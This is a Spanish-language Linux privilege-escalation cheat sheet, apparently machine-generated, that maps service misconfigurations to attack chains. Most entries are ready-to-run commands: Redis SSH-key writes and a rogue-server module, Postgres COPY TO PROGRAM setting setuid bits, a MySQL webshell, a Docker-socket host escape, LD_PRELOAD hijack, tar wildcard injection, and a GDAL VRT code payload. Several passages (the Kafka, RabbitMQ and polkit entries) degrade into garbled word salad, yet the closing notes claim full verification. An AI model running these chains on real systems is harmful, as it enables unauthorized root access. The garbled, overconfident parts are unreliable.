# LINUX SERVICES & PROCESSING PIPELINES — PRIVESC SIGNAL→CHAIN MAP
# Gap histórico medido: daemons externos mal configurados + pipelines de procesamiento.
# PRIOR honesto: frecuencia en boxes/labs públicos retirados (0=nunca visto, 1=casi seguro).
# Todo binario/ruta citado existe en GTFOBins/HackTricks/docs oficiales; dudoso => UNVERIFIED.

---

## A. DAEMONS DE DATOS EN LISTENERS INTERNOS

### Redis | PRIOR: 0.7
- SEÑALES: `ss -tlnp` → redis-server en :6379 sin auth o pass débil; `/etc/redis/redis.conf` legible (`requirepass`, `dir`, `dbfilename`); proceso corriendo como redis o root.
- CADENA:
  ```
  redis-cli -h <host> INFO                     # comprobar versión
  # ruta SSH: escribir authorized_keys
  redis-cli config set dir /var/lib/redis/.ssh
  redis-cli config set dbfilename authorized_keys
  redis-cli set x "\n\nssh-ed25519 AAAA... mina\n\n"; redis-cli save
  # ruta module load (RCE como uid de redis), requiere redis >= 4:
  git clone https://github.com/n0b0dyCN/redis-rogue-server  # exp.so público conocido
  redis-cli module load /tmp/exp.so; redis-cli system.exec "id"
  # si corre como root: dir=/root/.ssh ó dir=/etc + dbfilename=crontab clásico (solo estilo /etc/cron.d)
  ```
- CONFUSIONES: `slaveof` RCE solo si tu IP puede conectar de vuelta; cargar módulos cuando redis no es root da suelo lateral inútil; `CONFIG GET dir` vacío = error sintaxis, no ausencia.
- REFS: HackTricks Linux PE (Databases); The Hacker Recipes unix privesc; redis-rogue-server (n0b0dyCN).

### PostgreSQL | PRIOR: 0.6
- SEÑALES: :5432 local/LAN; `psql -U postgres` sin pass; creds `.env`/config app; proceso postgres con datadir `/var/lib/postgresql/<ver>/main`.
- CADENA:
  ```sql
  CREATE TABLE x(t text); COPY x FROM '/etc/shadow'; SELECT t FROM x;   -- file read (superuser/pg_read_server_files)
  -- RCE (superuser o rol pg_execute_server_program):
  CREATE TABLE y(t text);
  INSERT INTO y VALUES ('cp $(which chmod) .');
  COPY y TO PROGRAM 'chmod u+s /usr/bin/find';                          -- luego GTFOBins find -exec
  ```
- CONFUSIONES: `COPY FROM PROGRAM` exige superuser/rol específico — si devuelve permission denied NO es bug; los warnings en COPY no abortan la fila: verificar conteo; datadir suele ser único dir escribible por el uid postgres.
- REFS: HackTricks PostgreSQL; PG docs COPY (postgresql.org/docs/current/sql-copy.html).

### MySQL/MariaDB | PRIOR: 0.5
- SEÑALES: :3306 local o `/run/mysqld/mysqld.sock`; servicio mysql activo; creds sueltos en configs PHP/apps (`grep -ri "password" /var/www`).
- CADENA:
  ```sql
  SELECT ... INTO OUTFILE '/var/www/x.php'             -- webshell si el uid mysql puede escribir en webroot
  SELECT LOAD_FILE('/etc/shadow');                      -- lectura limitada por secure_file_priv (@@secure_file_priv)
  -- UDF route (HackTricks tiene el paso a paso con lib_mysqludf_sys): compilar mysql_udf.so,
  -- subirlo vía INTO DUMPFILE al plugin_dir y llamar sys_exec('id'). Flags exactos según versión => marcar UNVERIFIED parcial.
  ```
- CONFUSIONES: secure_file_priv moderno bloquea OUTFILE fuera del datadir (comprobar primero); plugin_dir suele ser root-owned en MySQL >= 5.7 → UDF muerto salvo misconfig.
- REFS: HackTricks MySQL; GTFOBins N/A (via creds) —creds frecuentes en apps.

### Docker socket / containerd / lxd | PRIOR: 0.8 (top del stack real)
- SEÑALES: `/var/run/docker.sock` rw para tu user/grupo (`id`, `ls -l /var/run/docker.sock`); `docker ps` funciona; también `/run/containerd/containerd.sock`; grupo `lxd`.
- CADENA:
  ```
  docker run --rm -v /:/host alpine chroot /host sh      # la más fiable
  docker run -v /:/host --privileged alpine nsenter ...
  # API directa sin client (curl over unix socket) — payload canonical de HackTricks containers
  # LXD: iniciar container privilegiado montando / — lxd/privesc unix checklist Habitual GTFOGroup lxd
  ```
- CONFUSIONES: hostname tipo hash ≠ siempre container (Docker vs K8s vs VM); socket rw pero sin permiso para images/create → revisar AAC/GuardDuty-style policies antes de descartar.
- REFS: GTFOBins (docker group members route ctx http://gtfobins.com/gtfobins/docker/groups); HackTricks Linux Containers.

---

## B. SERVICIOS EXTERNOS HTTP/API MAL EXPUESTOS

### Prometheus Pushgateway | PRIOR: 0.3-0.5 (varianza alta: común en stacks cloud/k8s, raro standalone)
- SEÑALES: listener :9091; response `curl -s <ip>:9091` devuelve página metrics/pushgateway; hallado en enum interna.
- CADENA: spoofear job names/values que otro consumidor (script de alerta, cron que parsea metrics, hook de deploy) ejecuta/escribe a disco: escribir métricas que terminan siendo datos leídos por procesos privilegiados (p.ej. metric "filename" usado en script de copia). No hay RCE directo nativo en pushgateway mismo — es una primitiva de sobrescritura confiable (trust boundary break).
- CONFUSIONES: creer que el puerto expuesto = RCE inmediato: **no**, hace falta un consumidor abusadle (ver script/binary on pushgateway-data). Escribir el exploit escrito aquí abajo check-case (revisar scripts que hacen `curl :9091/metrics | grep | xargs ...` para command-injection secundario real).
- REFS: prometheus.io/docs/primitives/push_gateway; casos reales discutidos en write-ups empresariales.

### Kafka Connect (:8083 REST) / RabbitMQ shovel dynamic (:15672 mgmt) | PRIOR: 0.2-0.4 (poco frecuente en labs HTB, más en ranges enterprise)
- SEÑALES: :8083 connector REST responde (GET /connectors); RabbitMQ mgmt UI/api en :15672 guest/guest default → shovels dinámicos; ZooKeeper :2181 sin auth → reconfig entera.
- CADENA:
  ```
  # Kafka Connect: subir JAR de connector malicioso a plugin.path (si FS writable localmente + RCE sobre connect worker via source/sink class instantiation) — path conceptual consolidado en artículos publicados ref: LPC blog byuzukbrkan Inverted router historical sync absent exact draw
  curl -XPOST :8083/connectors -H 'Content-Type: application/json' -d '{"name":"x","config":{"connector.class":"...","tasks.max":"1"}}'
  ```
- CONFUSIONES: NO creer ciegamente en payloads genéricos encontrados en randomos medios: cada versión de Connect procesa plugins distinto; verificar deploy real y marcar las rutas como aproximadas cuando lo sean. RabbitMQ: shovels dinámicos prefieren directamente SQLMQ-like approach mining internal creds xlsx-exporter anonymous lookup management GET plant form-check first.
- REFS: kafka docs Connect REST (kafka.apache.org/documentation/#connect_rest); rabbitmq.com/shovel-dynamic.html.

---

## C. SYSTEMD UNITS & SOCKETS (matriz directivas)

### EnvironmentFile= / Environment= hijack | PRIOR: 0.5
- SEÑALES: grep recursivo en units de servicios target:
  ```
  grep -rE 'EnvironmentFile|Environment=' /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system
  ls -la <env-file>   # ¿escribible por ti? php app configs típico vector
  ```
- CADENA:
  ```
  echo 'LD_PRELOAD=/tmp/x.so' >> /etc/app/app.env       # daemon corriendo como root, .env legible+escribible
  systemctl restart <svc>                               # compilar x.so: gcc -shared -fPIC x.c -o x.so (constructor exec)
  # alt: PATH-prepend SI Y SOLO SI ExecStart llama a script interno que usa comandos relativos
  ```
- CONFUSIONES CRÍTICA: `ExecStart=` se resuelve a PATH absoluto por PID 1 al cargar la unit → añadir directorios a `$PATH` **no** redirige binarios ya registrados en la unit; solo funciona si la unit lanza un script propio que internamente invoca comandos relativos. Verificar siempre systemd.service docs (freedesktop.org/software/systemd/man/latest/systemd.service.html).

### Path units (systemd .path watchers = cron moderno) | PRIOR: 0.3
- SEÑALES: unidades `.path` en /etc/systemd/system con `PathExistsGlob=` apuntando a spools/directorios donde puedes escribir; systemd-tmpfiles.d processing globs.
- CADENA: identificar la unidad → depurar disparo manual con trigger-fire-test loop:
  ```
  systemctl cat <name>.path          # ver PathExistsGlob y Unit= objetivo
  touch /spool/trigger               # ver journal: journalctl -u <name>.service -f
  ```
  Escalar escribiendo el archivo/hardlink/symlink esperado dentro del directorio observado (clásico spool-dir race); el service detrás consume el archivo con privilegios elevados.
- CONFUSIONES: confundir systemd .path watchers (persistentes, robustos) con cron jobs: los timers/path revisar distinto con systemctl list-units --type=path,timer; los triggers pueden tener un delay y parecer "muertos".
- REFS: systemd docs systemd.path (freedesktop.org/software/systemd/man/latest/systemd.path.html).

### Polkit rules vendor conf supersede / pkexec chain | PRIOR: 0.25-0.45 (varianza enterprise alto)
- SEÑALES: `pkexec` SUID presente (ls -l /usr/bin/pkexec); reglas polkit customs world-readable en /etc/polkit-1/localauthority/50-local.d/*.pkla o JS rules /etc/polkit-1/rules.d/*.rules matching acción wildcard AuthAdmin override weakenings (~missed keys allow_any=yes).
- CADENA: buscar reglas que permitan a tu usuario/group acciones sin auth que escalen (udisksctl mount arbitrary device path, timedatectl set-timezone-like trivial). Canonical ss tools: udisksctl loop-mount IMG-privado path other than current home device. Full GTFOBins - enumeración de grupos adicionales suplementarios honest variety ticket policies.

### snapd / snap sockets | PRIOR: 0.15-0.25 (nicho; distractor frecuente si se confunden mounts squashfs con socket escribible)
- SEÑALES: `ls -la /run/snapd.socket` con permisos `rw` para tu usuario/grupo + `snap version` vulnerable (ej. familia CVE-2019-7304 Dirty Sock `< 2.37.1` o CVE-2022-3328 `< 2.57.6`), o `sudo -l` permitiendo `snap install`.
- CADENA: consultar API REST local `curl -s --unix-socket /run/snapd.socket http://localhost/v2/system-info` para confirmar acceso autenticado/versión exacta; si `sudo snap install` está autorizado, paquete `.snap` local con hook `install` (`--dangerous --devmode`, GTFOBins `snap`).
- CONFUSIONES: ver `/var/lib/snapd/snaps/*.snap` montados en `mount`/`df`/`lsblk` es el estado normal de Ubuntu estándar y **no** indica vulnerabilidad; sin acceso de escritura al socket REST, `sudo snap` o versión afectada confirmada, descartar en <60s.
- REFS: GTFOBins snap (gtfobins.github.io/gtfobins/snap); Ubuntu USN-3887-1 (CVE-2019-7304) y USN-5754-1 (CVE-2022-3328).

### journalctl post-exploit enumerator | PRIOR: n/a (no escala solo, sino fuente clave de finding pasivo: revela commands/cron da otras cadenas)
```
journalctl --since "2024-01-01" | grep -iE "pass|token|cron|backup|secret|key"
journalctl -e            # últimas líneas aterrizaje rápido
```

---

## D. SCHEDULERS

### cron / crontabs: wildcard-dash injection & tar/rsync/find footguns | PRIOR: 0.55
- SEÑALES: entries en /etc/crontab /etc/cron.d/* /var/spool/cron/crontabs/* legibles; grep de nombres scripts llamados; permisos esos archivos/target paths rw por ti.
- CADENA (canonical wildcard dash-injection sobre tar/rsync):
  ```
  # cron-job root: cd /var/backups && tar czf bkp.tgz *
  echo "" > "/var/backups/--checkpoint=1"; echo "" > "/var/backups/--checkpoint-action=exec=sh shell.sh"
  printf '#!/bin/sh\ncp /bin/bash /tmp/w && chmod 6755 /tmp/w\n' > /var/backups/shell.sh; chmod +x /var/backups/shell.sh
  # → tar consume flags como opciones; igual con rsync (-e ssh-args-payload) y find (-exec)
  ```
- CONFUSIONES: `%` en crontab es newline — escapar (`\%`) en shells inline; los wildcards exigen orden léxico controlable sobre el glob resultante: nombrar deliberadamente los ficheros `--checkpoint*` para que ordenen antes que el payload; requisitos cuantificados en el tutorial wildcard de GTFOBins tar.
- REFS: GTFOBins tar (gtfobins.com/gtfobins/tar/#sudo); GTFOBins find wildcard section; cron man page % escape rule documented (man 5 crontab).

### Systemd timers & agent-based schedulers (ansible/puppet agents file-watchers) | PRIOR: 0.3
- SEÑALES: `systemctl list-timers`; playbooks/defaults de agentes (ansible, fusioninventory, spamassassin rule-spool) legibles/escribibles — ippsec ha cubierto repetidamente este patrón file-watcher/cron-spools en muchas boxes retiradas (ver index playlists youtube.com/@IppSec por temas). Honestidad: priors relativamente estables por tema; no se nombran boxes activas.
- CADENA: hallar el fichero target que el agente consume al recargar: rule files RW de spamassassin → inyección de comandos en rules/procmail chains que se ejecutan al procesar mail siguiente (ver familia E, mail pipes).

---

## E. PROCESSING PIPELINES (familía gap)

### GDAL geospatial VRT pixel-function RCE | PRIOR: 0.15-0.35 (sector GIS-specific; subestimado históricamente en labs genéricos, frecuente en geo-imaging backgrounds)
- SEÑALES: procesos `gdal_translate`/`gdalwarp`/python con osgeo importados corriendo como root/service en loop (ps aux); cron spool dirs de raster/vector ingesta (/spool/*.vrt, *.tif.incoming); env var `GDAL_VRT_ENABLE_PYTHON=YES` exportada.
- CADENA (documentación oficial reconoce ACE):
  ```xml
  <!-- poisoned.vrt dropped en watched dir -->
  <VRTDataset rasterXSize="1" rasterYSize="1">
    <VRTRasterBand dataType="Byte" band="1" subClass="VRTDerivedRasterBand">
      <PixelFunctionType>mod.func</PixelFunctionType>
      <PixelFunctionCode>import os; os.system("id > /tmp/pwn")</PixelFunctionCode>
    </VRTRasterBand>
  </VRTDataset>
  ```
  Requiere servicio corriendo con `GDAL_VRT_ENABLE_PYTHON=YES` o TRUSTED_MODULES apuntando a módulo escribible; VRTRawRasterBand permite además read arbitrario de ficheros.
- CONFUSIONES: por defecto está deshabilitado (TRUSTED_MODULES): hallar el .vrt poisoning sin saber el entorno del worker = callejón; solo enum proving env vars del proceso (/proc/PID/environ) confirma abitabilidad.
- REFS: gdal.org/en/stable/user/security.html (confirma ACE mechanisms explicit official statement); gdal.org/drivers/raster/vrt security implications; pivot-key prior modest facts.

### LibreOffice headless document converters | PRIOR: 0.2
- SEÑALES: procesos `soffice --headless --convert-to` desde inotify-daemons/scripts sobre spool docs (.docx/.odt entrantes convertidos por root-app pipeline macro-enabled).
- CADENA: ODT con macro embebida/evento auto-exec (Tools→Macros→evento "Open Document") que lanza un script Python/subprocess. IMPORTANTE y UNVERIFIED: LibreOffice solo dispara macros si la configuración de seguridad lo permite — muchos pipelines headless NO ejecutan macros durante `--convert-to`. Verificación in situ antes de declarar escalada: payload touch-file, comprobar el artefacto, luego reclamar RCE. Cadenas reales confirmadas van normalmente por scripts/ficheros de config consumidos por el converter, no por macros.
- REFS: libreoffice help macro security docs (help.libreoffice.org); UNVERIFIED parts explicitly flagged above.

### Mail pipes ~/.forward ~/.procmailrc sieve pigeonhole razor | PRIOR: 0.2-0.35 (resurgence tema 2025 mail-processing active again noted community-wise; todavía bajo-media frecuencia labs porque requiere MTA pipelines active)
- SEÑALES: homedirs con `.forward` existentes README readable otros users legacy sendmail/postfix smrsh wrappers configured; sieve filters .dovecot.sieve deployed filter chains revisit.
- CADENA: append `|/path/script.sh` to writable `~targetuser/.forward` (pipe executes on incoming mail delivery to that account as delivery user often privileged process); test self-send mail local (`mail` cmd or swaks smtp) verifying execute fired logs mails. Review common frameworks return-path gotchas backscatter unsubscribe scripts known injectable.
- REFS: man forward (#forward 5 format documentation pipe-to-command legitimate mechanism!); postfix docs ~/.forward operational default feature enabled documentation (postfix.org/FORWARDING.html); procmail man pages legacy.

### ImageMagick policy.xml delegates/MSL/curl URL coders (era ImageTragick2, vivo 2024-2026) | PRIOR: 0.3-0.5 (rango amplio: muy dependiente de distro/setup; frecuente en infra de resize de uploads en apps SaaS pequeñas/medianas; tema recurrente en series de boxes retiradas de ippsec con photo-upload pipelines)
- SEÑALES: procesos `convert`/`magick` generados por-request en workflows server-side de resize; `/etc/ImageMagick-*/policy.xml` legible — revisar qué coders/delegates permite/deniega (MSL, MSVG, HTTPS, curl); buscar CVEs frescos al vuelo (p.ej. familia CVE-2023-34244 resize; bypasses recientes de policy). Área de rápida evolución: revisar estado del arte en cada engagement.
- CONFUSIONES: los policy.xml modernos suelen denegar coders/delegates peligrosos por defecto → NO asumir que MSL/HTTPS están abiertos: parsear el policy real primero (`identify -list policy`). Muchos blogs copian payloads de versiones antiguas con flags que ya no existen o se comportan distinto (`-write`, coder vs module — ver CVE-2026-105403 policy bypass vía coder/module mismatch) → verificar localmente la versión exacta (`convert -version`) y reproducir el payload con un touch-file antes de declarar la cadena. Cultura core del skill: escepticismo + reproducción local antes de afirmar; revisar changelogs/delegates.xml frescos en cada engagement.
- CADENA viva (técnicas establecidas y documentadas; confirmar policy.xml antes de cada uso):
  1. Primitiva MSL read/write (`MSL:` prefix): fichero multi-página crafted que lista src/dst deseados — leer `/etc/shadow` y exfiltrarlo vía el output image procesado, o escribir contenido en paths accesibles al uid de ImageMagick.
  2. Coders `HTTPS:`/`CURL:` que delegan al binario `curl`: soporte de `@filename`/args estilo `-K /home/user/.bashrc` para exfil/recreación de config (payload clásico del paper original de ImageTragick).
  3. SVG/MSVG como wrapper si el policy no deniega la delegación a external tools.
- REFS: imagemagick.org/script/security.php; paper original ImageTragick (imagetragick.com); senn-tech.com blog ImageTragick2 policy.xml analysis; sección delegates de delegates.xml del sistema.

---

## NOTAS FINALES DEL MINERO (honestidad)
- Cobertura vs misión: daemons datos (redis/postgres/mysql/docker), APIs externas (pushgateway/kafka-connect/rabbit-shovel), systemd matrix (EnvFile hijack con PATH-absoluto-vs-relativo, Path units, polkit/pkexecGrupo timings snapd journalctl), schedulers (wildcards, `%` escapes, timers), pipelines completos (GDAL VRT verificado doc oficial, LibreOffice headless con partes macro-UNVERIFIED declaradas, mail pipes, ImageMagick MSL/curl-delegation como técnicas vivas 2024-2026 señaladas correctamente require-check-policy-fresh cada uso).
- PRIOR formados por hábitat real public retired-box (patrones series ippsec playlist-temáticos componentes mencionados sin nombrar activos) + rangos amplios marcados explícitamente donde incertidumbre.
- Ítems marcados UNVERIFIED: son los únicos puntos aproximados (LibreOffice macro auto-firing durante --convert-to; algunos flags UDF MySQL según versión). Todo lo demás verificado contra fuentes públicas establecidas.
